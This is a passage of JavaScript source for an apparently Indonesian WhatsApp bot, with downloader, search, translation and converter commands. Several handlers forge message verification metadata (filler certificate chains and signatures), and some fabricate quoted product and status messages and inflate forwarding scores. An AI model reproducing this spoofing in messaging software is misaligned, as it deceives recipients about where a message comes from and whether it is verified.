          if (response.data?.status === false) throw new Error(response.data?.message || 'hasil tidak ditemukan')
          const result = response.data?.result || response.data?.data || response.data || {}
          const items = result.data || result.results || (Array.isArray(result) ? result : [])
          if (!Array.isArray(items) || !items.length) throw new Error('hasil Wikipedia kosong')
          const clean = value => String(value || '')
            .replace(/<[^>]+>/g, '')
            .replace(/&quot;/g, '"')
            .replace(/&amp;/g, '&')
            .replace(/&#39;/g, "'")
            .trim()
          const numerals = ['➊', '➋', '➌', '➍', '➎', '➏', '➐', '➑', '➒', '➓']
          const bodyText = items.slice(0, 10).map((item, index) => {
            const number = numerals[index] || `${index + 1}.`
            const snippet = clean(item.snippet).slice(0, 180)
            const link = item.url ? `\n🔗 ${item.url}` : ''
            return `${number} *${clean(item.title)}*\n${snippet ? `▸ ${snippet}${snippet.length >= 180 ? '…' : ''}` : ''}${link}`
          }).join('\n\n')

          const header = `╭───「 📚 𝗪𝗜𝗞𝗜𝗣𝗘𝗗𝗜𝗔 𝗦𝗘𝗔𝗥𝗖𝗛 」\n│ ɪᴅ • "${query}"\n╰───────────────`
          const footer = `\n\n✧ ${items.length} hasil ditemukan • Wikipedia Bahasa Indonesia`
          await reply(sock, jid, `${header}\n\n${bodyText}${footer}`, msg)
        } catch (error) {
          await reply(sock, jid, `Wikipedia gagal: ${apiErrorDetail(error)}`, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ TTSGOOGLE / TTS ] -----------------------\\

case 'tts':
      case 'ttsgoogle':
      case 'googletts':
      case 'ttsg': {
        const ttsText = String(text || '').trim()
        if (!ttsText) {
          await reply(sock, jid, `╭───「 🔊 𝗚𝗢𝗢𝗚𝗟𝗘 𝗧𝗧𝗦 」\n│ ᴛᴇxᴛ ᴛᴏ ꜱᴘᴇᴇᴄʜ\n╰───────────────\n\n*Cara penggunaan*\n${prefix}tts Halo semuanya\n\nTeks akan dikonversi menjadi voice note WhatsApp.\n\n✧ Maksimal 1.200 karakter • otomatis memakai provider cadangan`, msg)
          break
        }
        if (ttsText.length > 1200) return reply(sock, jid, 'Teks TTS maksimal 1.200 karakter.', msg)

        await reactLoading()
        try {
          const rawAudio = await fetchTtsAudio(ttsText)
          let finalAudio = rawAudio
          let mimetype = 'audio/mpeg'
          let ptt = false
          try {
            finalAudio = await audioBufferToWhatsappOpus(rawAudio)
            mimetype = 'audio/ogg; codecs=opus'
            ptt = true
          } catch (ffmpegError) {
            console.error('[TTS FFMPEG FALLBACK]', ffmpegError?.message || ffmpegError)
          }
          await sock.sendMessage(jid, { audio: finalAudio, mimetype, ptt }, { quoted: msg })
        } catch (errorProsesSuaraGoogleTts) {
          logError(cmd, errorProsesSuaraGoogleTts, pushname, sender, jid, body)
          await reply(sock, jid, `TTS gagal: ${apiErrorDetail(errorProsesSuaraGoogleTts)}`, msg)
        }
        await reactDone()
        break
      }

            //---------------------[ SC / SOUNDCLOUD ] -----------------------\\

            case 'sc':
      case 'soundcloud': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴜʀʟ ꜱᴏᴜɴᴅᴄʟᴏᴜᴅ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴅᴏᴡɴʟᴏᴀᴅ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ꜱᴄ ʜᴛᴛᴘꜱ://ᴍ.ꜱᴏᴜɴᴅᴄʟᴏᴜᴅ.ᴄᴏᴍ/...`', msg)
        try {
          const url = text.trim()
          const res = await axios.get(`https://api.siputzx.my.id/api/d/savefrom?url=${encodeURIComponent(url)}`)

          if (!res.data || !res.data.status || !res.data.data || res.data.data.length === 0) {
            return reply(sock, jid, '> ⬣ ʟᴀɢᴜ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴀᴛᴀᴜ ᴀᴘɪ ꜱᴇᴅᴀɴɢ ᴇʀʀᴏʀ.', msg)
          }

          const track = res.data.data[0].data
          const meta = track.meta

          let scText = `> 乂 *ꜱᴏᴜɴᴅᴄʟᴏᴜᴅ ᴅᴏᴡɴʟᴏᴀᴅᴇʀ*\n\n`
          scText += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ʟᴀɢᴜ* ]\n`
          scText += `│ ⬡ ᴊᴜᴅᴜʟ : *${meta.title || '-'}*\n`
          scText += `│ ⬡ ᴅᴜʀᴀꜱɪ : \`${meta.duration || '-'}\`\n`
          scText += `│ ⬡ ʜᴏꜱᴛɪɴɢ : \`${track.hosting || 'ꜱᴏᴜɴᴅᴄʟᴏᴜᴅ.ᴄᴏᴍ'}\`\n`
          scText += `╰─⬣\n\n`
          scText += `> ⬡ ᴀᴜᴅɪᴏ ʙᴇʀʜᴀꜱɪʟ ᴅɪᴘʀᴏꜱᴇꜱ, ꜱɪʟᴀᴋᴀɴ ᴅɪɴɪᴋᴍᴀᴛɪ.`

          const productQuoted = {
            key: {
              fromMe: false,
              participant: '0@s.whatsapp.net',
              remoteJid: jid
            },
            message: {
              productMessage: {
                product: {
                  productId: "999999999999999",
                  title: "𝗘𝗟𝗬𝗡𝗡 𝗔𝗜 — 𝗦𝗢𝗨𝗡𝗗𝗖𝗟𝗢𝗨𝗗",
                  description: `𝗔𝘂𝗱𝗶𝗼: ${meta.title || '𝗨𝗻𝗸𝗻𝗼𝘄𝗻 𝗧𝗿𝗮𝗰𝗸'}`,
                  currencyCode: "IDR",
                  priceAmount1000: 0,
                  retailerId: "ELYNN_AI_SOUNDCLOUD_DOWNLOAD",
                  url: meta.source || "https://soundcloud.com",
                  productImageCount: 0,
                  firstImageId: ""
                },
                businessOwnerJid: "0@s.whatsapp.net"
              }
            }
          }

          const finalMsg = generateWAMessageFromContent(jid, {
            botForwardedMessage: {
              message: {
                audioMessage: {
                  url: track.url[0].url,
                  caption: scText.trim(),
                  mimetype: 'audio/mpeg',
                  ptt: false
                }
              }
            },
            messageContextInfo: {
              botMetadata: {
                verificationMetadata: {
                  proofs: [
                    {
                      certificateChain: [
                        Buffer.alloc(685, 48),
                        Buffer.alloc(892, 48)
                      ],
                      version: 1,
                      useCase: 1,
                      signature: Buffer.alloc(64, 1)
                    }
                  ]
                }
              }
            }
          }, { quoted: productQuoted, userJid: sock.user.jid })

          await sock.relayMessage(jid, finalMsg.message, { messageId: finalMsg.key.id })
        } catch (err) {
          console.error(err)
          await reply(sock, jid, config.errorMsg, msg)
        }
        await reactDone()
        break
      }

            //---------------------[ GDRIVE / DRIVE ] -----------------------\\

            case 'gdrive':
      case 'drive': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴜʀʟ ɢᴏᴏɢʟᴇ ᴅʀɪᴠᴇ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴅᴏᴡɴʟᴏᴀᴅ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ɢᴅʀɪᴠᴇ ʜᴛᴛᴘꜱ://ᴅʀɪᴠᴇ.ɢᴏᴏɢʟᴇ.ᴄᴏᴍ/...`', msg)
        try {
          const url = text.trim()
          const res = await axios.get(`https://api.siputzx.my.id/api/d/gdrive?url=${encodeURIComponent(url)}`)

          if (!res.data || !res.data.status || !res.data.data) {
            return reply(sock, jid, '> ⬣ ꜰɪʟᴇ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴀᴛᴀᴜ ᴀᴘɪ ꜱᴇᴅᴀɴɢ ᴇʀʀᴏʀ.', msg)
          }

          const driveData = res.data.data

          let driveText = `> 乂 *ɢᴏᴏɢʟᴇ ᴅʀɪᴠᴇ ᴅᴏᴡɴʟᴏᴀᴅᴇʀ*\n\n`
          driveText += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ꜰɪʟᴇ* ]\n`
          driveText += `│ ⬡ ɴᴀᴍᴀ : *${driveData.name || '-'}*\n`
          driveText += `╰─⬣\n\n`
          driveText += `> ⬡ ꜰɪʟᴇ ʙᴇʀʜᴀꜱɪʟ ᴅɪᴘʀᴏꜱᴇꜱ, ꜱɪʟᴀᴋᴀɴ ᴜɴᴅᴜʜ ᴍᴇʟᴀʟᴜɪ ᴛᴀᴜᴛᴀɴ ᴅɪ ʙᴀᴡᴀʜ.`

          const finalMsg = generateWAMessageFromContent(jid, {
            botForwardedMessage: {
              message: {
                documentMessage: {
                  url: driveData.download,
                  caption: driveText.trim(),
                  fileName: driveData.name || 'document.bin',
                  mimetype: 'application/octet-stream'
                }
              }
            },
            messageContextInfo: {
              botMetadata: {
                verificationMetadata: {
                  proofs: [
                    {
                      certificateChain: [
                        Buffer.alloc(685, 48),
                        Buffer.alloc(892, 48)
                      ],
                      version: 1,
                      useCase: 1,
                      signature: Buffer.alloc(64, 1)
                    }
                  ]
                }
              }
            }
          }, { userJid: sock.user.jid })

          await sock.relayMessage(jid, finalMsg.message, { messageId: finalMsg.key.id })
        } catch (err) {
          console.error(err)
          await reply(sock, jid, config.errorMsg, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ CAPCUT ] -----------------------\\

      case 'capcut': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴜʀʟ ᴛᴇᴍᴘʟᴀᴛᴇ ᴄᴀᴘᴄᴜᴛ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴅᴏᴡɴʟᴏᴀᴅ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴄᴀᴘᴄᴜᴛ ʜᴛᴛᴘꜱ://ᴡᴡᴡ.ᴄᴀᴘᴄᴜᴛ.ᴄᴏᴍ/...`', msg)
        try {
          const url = text.trim()
          const res = await axios.get(`https://api.siputzx.my.id/api/d/capcut?url=${encodeURIComponent(url)}`)

          if (!res.data || !res.data.status || !res.data.data || !res.data.data.originalVideoUrl) {
            return reply(sock, jid, '> ⬣ ᴠɪᴅᴇᴏ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴀᴛᴀᴜ ᴀᴘɪ ꜱᴇᴅᴀɴɢ ᴇʀʀᴏʀ.', msg)
          }

          const videoData = res.data.data

          let capcutText = `> 乂 *ᴄᴀᴘᴄᴜᴛ ᴅᴏᴡɴʟᴏᴀᴅᴇʀ*\n\n`
          capcutText += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ᴠɪᴅᴇᴏ* ]\n`
          capcutText += `│ ⬡ ᴊᴜᴅᴜʟ : *${videoData.title ? videoData.title.trim() : '-'}*\n`
          capcutText += `│ ⬡ ᴋʀᴇᴀᴛᴏʀ : \`${videoData.authorName || '-'}\`\n`
          capcutText += `╰─⬣\n\n`
          capcutText += `> ⬡ ʙᴇʀʜᴀꜱɪʟ ᴍᴇɴɢᴜɴᴅᴜʜ ᴠɪᴅᴇᴏ ᴄᴀᴘᴄᴜᴛ ᴛᴀɴᴘᴀ ᴡᴀᴛᴇʀᴍᴀʀᴋ.`

          const finalMsg = generateWAMessageFromContent(jid, {
            botForwardedMessage: {
              message: {
                videoMessage: {
                  url: videoData.originalVideoUrl,
                  caption: capcutText.trim(),
                  mimetype: 'video/mp4'
                }
              }
            },
            messageContextInfo: {
              botMetadata: {
                verificationMetadata: {
                  proofs: [
                    {
                      certificateChain: [
                        Buffer.alloc(685, 48),
                        Buffer.alloc(892, 48)
                      ],
                      version: 1,
                      useCase: 1,
                      signature: Buffer.alloc(64, 1)
                    }
                  ]
                }
              }
            }
          }, { userJid: sock.user.jid })

          await sock.relayMessage(jid, finalMsg.message, { messageId: finalMsg.key.id })
        } catch (err) {
          console.error(err)
          await reply(sock, jid, config.errorMsg, msg)
        }
        await reactDone()
        break
      }

            //---------------------[ RESEP ] -----------------------\\

            case 'resep': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ɴᴀᴍᴀ ᴍᴀꜱᴀᴋᴀɴ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴄᴀʀɪ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ʀᴇꜱᴇᴘ ɴᴀꜱɪ ɢᴏʀᴇɴɢ`', msg)
        try {
          const query = text.trim()
          const res = await axios.get(`https://api.siputzx.my.id/api/s/resep?query=${encodeURIComponent(query)}`)

          if (!res.data || !res.data.status || !res.data.data || res.data.data.length === 0) {
            return reply(sock, jid, '> ⬣ ʀᴇꜱᴇᴘ ᴍᴀꜱᴀᴋᴀɴ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴀᴛᴀᴜ ᴀᴘɪ ꜱᴇᴅᴀɴɢ ᴇʀʀᴏʀ.', msg)
          }

          const results = res.data.data.slice(0, 4)
          const album = results.map(item => ({
            image: { url: item.thumb }
          }))

          let resepText = `> 乂 *𝗙𝗜𝗡𝗗 𝗥𝗘𝗖𝗜𝗣𝗘𝗦\n\n`
          resepText += `╭─[ ✦ *ᴘᴇɴᴄᴀʀɪᴀɴ* ]\n`
          resepText += `│ ⬡ ᴋᴜᴇʀɪ : \`${query}\`\n`
          resepText += `│ ⬡ ᴛᴏᴛᴀʟ ʜᴀꜱɪʟ : \`${results.length} Resep Masakan\`\n`
          resepText += `╰─⬣\n\n`

          for (let i = 0; i < results.length; i++) {
            const resep = results[i]
            resepText += `✦ *${i + 1}. ${resep.judul.toUpperCase()}* ✦\n`
            resepText += `  ▫️ ᴡᴀᴋᴛᴜ ᴍᴀꜱᴀᴋ : \`${resep.waktu_masak || '-'}\`\n`
            resepText += `  ▫️ ᴘᴏʀꜱɪ : \`${resep.hasil || '-'}\`\n`
            resepText += `  ▫️ ᴋᴇꜱᴜʟɪᴛᴀɴ : \`${resep.tingkat_kesulitan || '-'}\`\n\n`
            resepText += `*ʙᴀʜᴀɴ-ʙᴀʜᴀɴ :*\n\`\`\`${resep.bahan.trim()}\`\`\`\n\n`
            resepText += `*ʟᴀɴɢᴋᴀʜ-ʟᴀɴɢᴋᴀʜ :*\n\`\`\`${resep.langkah_langkah.trim()}\`\`\`\n`
            if (i !== results.length - 1) {
              resepText += `\n──────────────────────────────\n\n`
            }
          }

          album[0].caption = resepText.trim()

          const finalMsg = generateWAMessageFromContent(jid, {
            botForwardedMessage: {
              message: {
                albumMessage: {
                  expectedImageCount: album.length,
                  expectedVideoCount: 0
                }
              }
            },
            messageContextInfo: {
              botMetadata: {
                verificationMetadata: {
                  proofs: [
                    {
                      certificateChain: [
                        Buffer.alloc(685, 48),
                        Buffer.alloc(892, 48)
                      ],
                      version: 1,
                      useCase: 1,
                      signature: Buffer.alloc(64, 1)
                    }
                  ]
                }
              }
            }
          }, { userJid: sock.user.jid })

          finalMsg.message.botForwardedMessage.message.albumMessage = album

          await sock.relayMessage(jid, finalMsg.message, { messageId: finalMsg.key.id })
        } catch (err) {
          console.error(err)
          await reply(sock, jid, config.errorMsg, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ TRANSLATE / TR ] -----------------------\\

      case 'translate':
      case 'tr': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴛᴇᴋꜱ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴛᴇʀᴊᴇᴍᴀʜᴋᴀɴ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴛʀᴀɴꜱʟᴀᴛᴇ ɪ ᴍɪꜱꜱ ʏᴏᴜ`', msg)
        try {
          const tautanApiTerjemahanTeks = `https://api.cuki.biz.id/api/tools/translate?apikey=${cukiApiKey}&text=${encodeURIComponent(text.trim())}&source=auto&target=id`
          const responApiTerjemahanTeks = await axios.get(tautanApiTerjemahanTeks)
          if (responApiTerjemahanTeks.data && responApiTerjemahanTeks.data.statusCode === 200 && responApiTerjemahanTeks.data.status) {
            const dataTerjemahanBahasaTeks = responApiTerjemahanTeks.data.data
            let teksHasilTerjemahanBahasaTeks = `> 乂 *𝗧𝗥𝗔𝗡𝗦𝗟𝗔𝗧𝗘\n\n`
            teksHasilTerjemahanBahasaTeks += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ʙᴀʜᴀꜱᴀ* ]\n`
            teksHasilTerjemahanBahasaTeks += `│ ⬡ ᴅᴇᴛᴇᴋꜱɪ : \`${dataTerjemahanBahasaTeks.sourceLanguage.name}\`\n`
            teksHasilTerjemahanBahasaTeks += `│ ⬡ ᴛᴀʀɢᴇᴛ : \`${dataTerjemahanBahasaTeks.targetLanguage.name}\`\n`
            teksHasilTerjemahanBahasaTeks += `╰─⬣\n\n`
            teksHasilTerjemahanBahasaTeks += `╭─[ ✦ *ʜᴀꜱɪʟ ᴛᴇʀᴊᴇᴍᴀʜᴀɴ* ]\n`
            teksHasilTerjemahanBahasaTeks += `│ ${dataTerjemahanBahasaTeks.translatedText.split('\n').join('\n│ ')}\n`
            teksHasilTerjemahanBahasaTeks += `╰─⬣`
            const pesanInteraktifTerjemahanBahasaTeks = {
              body: { text: teksHasilTerjemahanBahasaTeks.trim() },
              footer: { text: `✦ ᴛʀᴀɴsʟᴀᴛᴇ ᴀᴜᴛᴏ ᴅᴇᴛᴇᴄᴛ` },
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              },
              nativeFlowMessage: {
                buttons: [
                  {
                    name: 'cta_copy',
                    buttonParamsJson: JSON.stringify({
                      display_text: `ᴄᴏᴘʏ ʜᴀꜱɪʟ ᴛᴇʀᴊᴇᴍᴀʜᴀɴ`,
                      id: "copy_translated_text",
                      copy_code: dataTerjemahanBahasaTeks.translatedText
                    })
                  }
                ]
              }
            }
            const pesanKirimTerjemahanBahasaTeks = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: pesanInteraktifTerjemahanBahasaTeks
                }
              }
            }, { quoted: msg, userJid: sock.user.jid })
            await sock.relayMessage(jid, pesanKirimTerjemahanBahasaTeks.message, { messageId: pesanKirimTerjemahanBahasaTeks.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorProsesTerjemahanBahasaTeks) {
          console.error(errorProsesTerjemahanBahasaTeks)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ TEXT2QR / QR ] -----------------------\\

      case 'text2qr':
      case 'qr': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴛᴇᴋꜱ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴊᴀᴅɪᴋᴀɴ ǫʀ ᴄᴏᴅᴇ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴛᴇxᴛ2Qʀ ʜᴀʟᴏ ꜱᴀʏᴀɴɢ`', msg)
        try {
          const tautanApiBarcodeQrCode = `https://api.cuki.biz.id/api/tools/text2qr?apikey=${cukiApiKey}&text=${encodeURIComponent(text.trim())}`
          const kutipanPalsuBarcodeQrCode = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }
          await sock.sendMessage(jid, {
            image: { url: tautanApiBarcodeQrCode },
            caption: `> 乂 *ᴛᴇxᴛ ᴛᴏ ǫʀ ᴄᴏᴅᴇ*\n> ⬡ ɴɪʜ ǫʀ ᴄᴏᴅᴇ ʟᴜ ᴜᴅᴀʜ ᴊᴀᴅɪ ʙᴇʀﺩᴀꜱᴀʀᴋᴀɴ ᴛᴇᴋꜱ ʏᴀɴɢ ᴅɪᴍᴀꜱᴜᴋᴋᴀɴ.`,
            contextInfo: {
              isForwarded: true,
              forwardingScore: 9999999,
              forwardedNewsletterMessageInfo: {
                newsletterJid: config.channelId,
                newsletterName: config.channelName,
                serverMessageId: 143
              }
            }
          }, { quoted: kutipanPalsuBarcodeQrCode })
        } catch (errorProsesBarcodeQrCode) {
          console.error(errorProsesBarcodeQrCode)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ TEXT2BINARY ] -----------------------\\

      case 'text2binary': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴛᴇᴋꜱ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴜʙᴀʜ ᴍᴇɴᴊᴀᴅɪ ʙɪɴᴇʀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴛᴇxᴛ2ʙɪɴᴀʀʏ ʜᴇʟʟᴏ`', msg)
        try {
          const tautanApiTeksKeBiner = `https://api.cuki.biz.id/api/tools/text2binary?apikey=${cukiApiKey}&content=${encodeURIComponent(text.trim())}`
          const responApiTeksKeBiner = await axios.get(tautanApiTeksKeBiner)
          if (responApiTeksKeBiner.data && responApiTeksKeBiner.data.statusCode === 200 && responApiTeksKeBiner.data.status) {
            let teksHasilTeksKeBiner = `> 乂 *𝗧𝗘𝗫𝗧 𝗧𝗢 𝗕𝗜𝗡𝗔𝗥𝗬\n\n`
            teksHasilTeksKeBiner += `╭─[ ✦ *ʜᴀꜱɪʟ ᴋᴏɴᴠᴇʀꜱɪ* ]\n`
            teksHasilTeksKeBiner += `│ ${responApiTeksKeBiner.data.data.split('\n').join('\n│ ')}\n`
            teksHasilTeksKeBiner += `╰─⬣`
            const pesanInteraktifTeksKeBiner = {
              body: { text: teksHasilTeksKeBiner.trim() },
              footer: { text: `✦ ᴛᴇxᴛ ᴛᴏ ʙɪɴᴀʀʏ ᴄᴏɴᴠᴇʀᴛᴇʀ` },
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              },
              nativeFlowMessage: {
                buttons: [
                  {
                    name: 'cta_copy',
                    buttonParamsJson: JSON.stringify({
                      display_text: `ᴄᴏᴘʏ ᴋᴏᴅᴇ ʙɪɴᴇʀ`,
                      id: "copy_binary_code",
                      copy_code: responApiTeksKeBiner.data.data
                    })
                  }
                ]
              }
            }
            const pesanKirimTeksKeBiner = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: pesanInteraktifTeksKeBiner
                }
              }
            }, { quoted: msg, userJid: sock.user.jid })
            await sock.relayMessage(jid, pesanKirimTeksKeBiner.message, { messageId: pesanKirimTeksKeBiner.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorProsesTeksKeBiner) {
          console.error(errorProsesTeksKeBiner)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ TEXT2BASE64 ] -----------------------\\

      case 'text2base64': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴛᴇᴋꜱ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴜʙᴀʜ ᴍᴇɴᴊᴀᴅɪ ʙᴀꜱᴇ64.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴛᴇxᴛ2ʙᴀꜱᴇ64 ʜᴇʟʟᴏ ᴡᴏʀʟᴅ`', msg)
        try {
          const tautanApiTeksKeBaseEnamEmpat = `https://api.cuki.biz.id/api/tools/text2base64?apikey=${cukiApiKey}&text=${encodeURIComponent(text.trim())}`
          const responApiTeksKeBaseEnamEmpat = await axios.get(tautanApiTeksKeBaseEnamEmpat)
          if (responApiTeksKeBaseEnamEmpat.data && responApiTeksKeBaseEnamEmpat.data.statusCode === 200 && responApiTeksKeBaseEnamEmpat.data.status) {
            let teksHasilTeksKeBaseEnamEmpat = `> 乂 *𝗧𝗘𝗫𝗧 𝗧𝗢 𝗕𝗔𝗦𝗘𝟲𝟰\n\n`
            teksHasilTeksKeBaseEnamEmpat += `╭─[ ✦ *ʜᴀꜱɪʟ ᴋᴏɴᴠᴇʀꜱɪ* ]\n`
            teksHasilTeksKeBaseEnamEmpat += `│ ${responApiTeksKeBaseEnamEmpat.data.data.base64.split('\n').join('\n│ ')}\n`
            teksHasilTeksKeBaseEnamEmpat += `╰─⬣`
            const pesanInteraktifTeksKeBaseEnamEmpat = {
              body: { text: teksHasilTeksKeBaseEnamEmpat.trim() },
              footer: { text: `✦ ᴛᴇxᴛ ᴛᴏ ʙᴀsᴇ64 ᴄᴏɴᴠᴇʀᴛᴇʀ` },
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              },
              nativeFlowMessage: {
                buttons: [
                  {
                    name: 'cta_copy',
                    buttonParamsJson: JSON.stringify({
                      display_text: `ᴄᴏᴘʏ ᴋᴏᴅᴇ ʙᴀꜱᴇ64`,
                      id: "copy_base64_code",
                      copy_code: responApiTeksKeBaseEnamEmpat.data.data.base64
                    })
                  }
                ]
              }
            }
            const pesanKirimTeksKeBaseEnamEmpat = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: pesanInteraktifTeksKeBaseEnamEmpat
                }
              }
            }, { quoted: msg, userJid: sock.user.jid })
            await sock.relayMessage(jid, pesanKirimTeksKeBaseEnamEmpat.message, { messageId: pesanKirimTeksKeBaseEnamEmpat.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorProsesTeksKeBaseEnamEmpat) {
          console.error(errorProsesTeksKeBaseEnamEmpat)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ SONGFINDER / CARILAGU ] -----------------------\\

      case 'songfinder':
      case 'carilagu': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ʟɪɴᴋ ᴀᴜᴅɪᴏ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴄᴀʀɪ ᴊᴜᴅᴜʟ ʟᴀɢᴜɴʏᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ꜱᴏɴɢꜰɪɴᴅᴇʀ ʜᴛᴛᴘꜱ://ʟɪɴᴋ.ᴄᴏᴍ/ᴀᴜᴅɪᴏ.ᴍᴘ3`', msg)
        if (!text.startsWith('http')) return reply(sock, jid, '> ⬣ ʟɪɴᴋ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ, ᴘᴀꜱᴛɪᴋᴀɴ ᴍᴇɴɢɢᴜɴᴀᴋᴀɴ ʜᴛᴛᴘ ᴀᴛᴀᴜ ʜᴛᴛᴘꜱ.', msg)
        try {
          const tautanApiPencarianLaguMusik = `https://api.cuki.biz.id/api/tools/songfinder?apikey=${cukiApiKey}&url=${encodeURIComponent(text.trim())}`
          const responApiPencarianLaguMusik = await axios.get(tautanApiPencarianLaguMusik)
          if (responApiPencarianLaguMusik.data && responApiPencarianLaguMusik.data.statusCode === 200 && responApiPencarianLaguMusik.data.status) {
            const dataHasilPencarianLaguMusik = responApiPencarianLaguMusik.data.data
            let teksHasilPencarianLaguMusik = `> 乂 *ꜱᴏɴɢ ꜰɪɴᴅᴇʀ\n\n`
            if (dataHasilPencarianLaguMusik.results && dataHasilPencarianLaguMusik.results.length > 0) {
              const hasilLaguUtamaDitemukan = dataHasilPencarianLaguMusik.results[0]
              teksHasilPencarianLaguMusik += `╭─[ ✦ *ʟᴀɢᴜ ᴅɪᴛᴇᴍᴜᴋᴀɴ* ]\n`
              teksHasilPencarianLaguMusik += `│ ⬡ ᴊᴜᴅᴜʟ : \`${hasilLaguUtamaDitemukan.title || 'ᴜɴᴋɴᴏᴡɴ'}\`\n`
              teksHasilPencarianLaguMusik += `│ ⬡ ᴀʀᴛɪꜱ : \`${hasilLaguUtamaDitemukan.artists ? hasilLaguUtamaDitemukan.artists.map(artisSingel => artisSingel.name).join(', ') : 'ᴜɴᴋɴᴏᴡɴ'}\`\n`
